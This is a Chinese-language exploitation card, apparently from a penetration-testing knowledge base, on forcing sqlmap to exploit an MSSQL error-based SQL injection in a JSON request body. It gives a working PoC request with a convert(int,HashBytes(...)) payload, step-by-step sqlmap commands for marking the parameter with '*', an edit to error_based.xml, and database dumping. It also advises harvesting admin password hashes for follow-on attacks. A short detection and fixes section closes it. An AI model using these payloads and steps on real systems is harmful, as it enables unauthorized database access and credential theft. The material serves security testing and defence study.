---
id: web-generic-sqli-sqlmap-json-star-mark-error-payload-level
title: sqlmap 打 JSON 注入点：body 内手动加 * 标记，并把 error_based.xml 中 convert() 报错 payload 的 level 3 降到 1
type: scenario
domain: web
path: web/generic/sqli
technique: sqlmap-json-star-mark-error-payload-level
tags:
- sqli
- sqlmap
- json
- mssql
- error-based
- payload-xml
- injection-point
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-20'
verification:
  verified_by: verifier-V965
  verified_at: '2026-11-20T07:15:49+08:00'
  notes: '已对照原文与图19-26核对：JSON projectType的convert(int,HashBytes(...))报错回显、-p projectType报参数不存在、body内加*、error_based.xml level 3/risk 1改1、JSON #1* error-based成功、current user is DBA: False均一致。未验证点：sqlmap 1.4未复跑，新版sqlmap行为可能不同（卡内已注明）。'
url: /docs/web/generic/sqli/web-generic-sqli-sqlmap-json-star-mark-error-payload-level/
draft: false
kb_aliases:
- sqlmap JSON参数不识别
- 手动加星号注入点
- error_based.xml level
- convert报错注入
- MSSQL报错注入sqlmap
- JSON body 注入点标记
---

## 一句话结论

JSON 请求体的注入点常让旧版 sqlmap“看不见参数”（`-p` 指定后报 all testable parameters not present），此时在 JSON 值里手动放一个 `*` 作为注入点标记即可让 sqlmap 在自定义位置测试；若目标只吃 `convert(int,…)` 这类报错 payload，而该 payload 在 `data/xml/payloads/error_based.xml` 中被 `<level>3</level>` 门控、低 level 跑不出来，把该 payload 的 level 改成 1（或直接提高 `--level`）后 sqlmap 就能识别中文报错注入并拖库。

## 原理

- **`*` 是 sqlmap 的自定义注入点标记**：sqlmap 会把请求中 `*` 所在位置当作可替换点，并在该位置注入测试 payload；对 JSON、XML 等 sqlmap 解析器覆盖不好的请求体，这是绕过参数识别失败的直接手段。请求文件里写 `"projectType":"*"`，sqlmap 输出中即出现 `Parameter: JSON #1* ((custom) POST)`。
- **payload 受 level/risk 门控**：sqlmap 的每种注入技术由 `data/xml/payloads/*.xml` 中的 `<test>` 定义驱动，`<level>` 表示需要的探测等级，`<risk>` 表示风险等级；默认 `--level 1 --risk 1` 只启用低等级 payload。
- **MSSQL 报错注入的典型 payload 是 convert 型**：`CONVERT(INT,(SELECT ...))` 把查询结果强转 int，类型转换错误会连同查询内容一起回显；本例错误信息形如 `Conversion failed when converting the nvarchar value '0x…' to data type int`。该 `<test>` 在 error_based.xml 中标记为 level 3，所以 `--level 2` 也不会选用它。
- **为什么改为 1 有效**：把 `<level>3</level>` 改成 `<level>1</level>` 后，该 payload 在默认等级即被选中，sqlmap 用 convert 报错方式确认并取数；本例随后 dump 出库表数据（当前账号非 DBA，但可读业务库）。
- **本质**：sqlmap 的“没测出来”不等于“没有注入”，可能只是参数没被识别或可用 payload 被等级过滤；理解 payload XML 结构就能定向放开。

## 触发条件

- POST 请求体为 `application/json`，其中某字符串/数值字段被拼接进 SQL（本例为 `projectType`）。
- 目标数据库为 MSSQL（或 Sybase），且开启了详细错误回显（ASP.NET/IIS 常见）。
- sqlmap 版本较旧或对该 JSON 结构解析失败，`-p` 提示参数不存在。
- 本机可编辑 sqlmap 的 payload XML（或愿意调整 `--level/--risk`）。

## 利用步骤

1. 先用 xray/Burp 等发现并手工确认注入：在 JSON 字段构造 `convert(int,sys.fn_sqlvarbasetostr(HashBytes('MD5','<随机数>')))`，观察响应是否回显类型转换错误与哈希值，确认报错注入可用。
2. 保存完整原始请求为文件（含 `Content-Type: application/json`、Cookie 等），先跑 `sqlmap -r req.txt -p projectType --random-agent --dbms=mssql`，若提示参数不在请求数据中，说明 JSON 未被正确解析。
3. 回到 Burp，把目标字段的值改为 `*`（如 `"projectType":"*"`），保存新请求；或直接在请求文件中加入 `*`。
4. 再次运行 sqlmap。若报“all tested parameters do not appear to be injectable”，尝试 `--level 3 --risk 2`；仍不识别时，打开本地 `data/xml/payloads/error_based.xml`，找到 `Microsoft SQL Server/Sybase error-based - Parameter replace` 对应的 `<test>`，把 `<level>3</level>` 改为 `<level>1</level>`。
5. 重跑 `sqlmap -r req.txt --random-agent --dbms=mssql --batch`，确认输出中出现 `Parameter: JSON #1* ((custom) POST)`、`Type: error-based`、`Title: Microsoft SQL Server/Sybase error-based - Parameter replace`。
6. 按需 `--dbs`、`--tables`、`--dump` 取数；若当前账号非 DBA，优先在业务库找管理员口令哈希、配置与上传路径等后续利用素材。

## PoC

```http
POST /api/MobileServiceAPI/GetUseStatusInfo HTTP/1.1
Host: target.example.com
Content-Type: application/json
X-Requested-With: XMLHttpRequest

{"adcd":"","equipType":0,"projectName":"","projectType":"convert(int,sys.fn_sqlvarbasetostr(HashBytes('MD5','1797973667')))","userCode":"61A670EA-XXXX"}
```

```text
# 响应（节选）
{"success":false,"message":"Conversion failed when converting the nvarchar value '0xd7f5…' to data type int."}
```

```text
# sqlmap 1.4 的 payload 定义（data/xml/payloads/error_based.xml，节选）
<test>
  <title>Microsoft SQL Server/Sybase error-based - Parameter replace</title>
  <type>2</type>
  <level>3</level>   <!-- 改为 1 -->
  <risk>1</risk>
  <vector>CONVERT(INT,(SELECT '[DELIMITER_START]'+([QUERY])+'[DELIMITER_STOP]'))</vector>
  <request><payload>CONVERT(INT,(SELECT ...))</payload></request>
</test>
```

```bash
# 加 * 标记后
sqlmap -r req.txt --random-agent --dbms=mssql --batch --dbs
# 若报错注入不被选中，可先尝试
sqlmap -r req.txt --random-agent --dbms=mssql --level 3 --risk 2 --batch
```

## 变体与关联

- 变体：不同版本的 sqlmap 对 JSON 支持不同；新版可直接 `--level 5` 并让 sqlmap 自己解析 JSON，此时无需手改 XML。
- 变体：若目标不回显详细错误，改用布尔/时间盲注，或在同一 JSON 字段用 `WAITFOR DELAY`、`IF(...)` 构造条件。
- 变体：报错 payload 回显长度受限时，用 `CHAR()` 拼接或 `FOR XML PATH` 分块取数，见关联卡。
- 关联：[[web-generic-sqli-mssql-error-stuff-quotename-batch-dump]]（MSSQL 报错注入批量拖库）、[[web-generic-sqli-json-unicode-escape-charunicodeescape-mssql]]（JSON 注入的 Unicode 转义绕 WAF）、[[web-generic-sqli-dotnet-handler-mssql-param-concat-version]]（.NET 参数直拼 MSSQL 报错）。
- 边界：关闭详细错误、DB 账号权限极低、WAF 拦截 `convert(`/`CHAR(` 且参数化查询已修复时，本手法不成立或需换技术。

## 检测与防御

- 检测：响应中出现 `Conversion failed when converting` 等数据库原始错误；请求体含 `convert(int`、`char(`、`waitfor delay`、`hashbytes` 等关键字；同一 JSON 字段出现 `*` 或异常长表达式。
- 修复：全部查询参数化（ADO.NET SqlParameter 等），禁止字符串拼接；统一异常处理，不向前端返回数据库错误详情。
- 加固：数据库账号最小权限（只读业务库、非 DBA）；WAF 对 JSON 递归解析并拦截报错注入特征；上线前用 sqlmap/自研用例对 JSON 接口做注入回归。
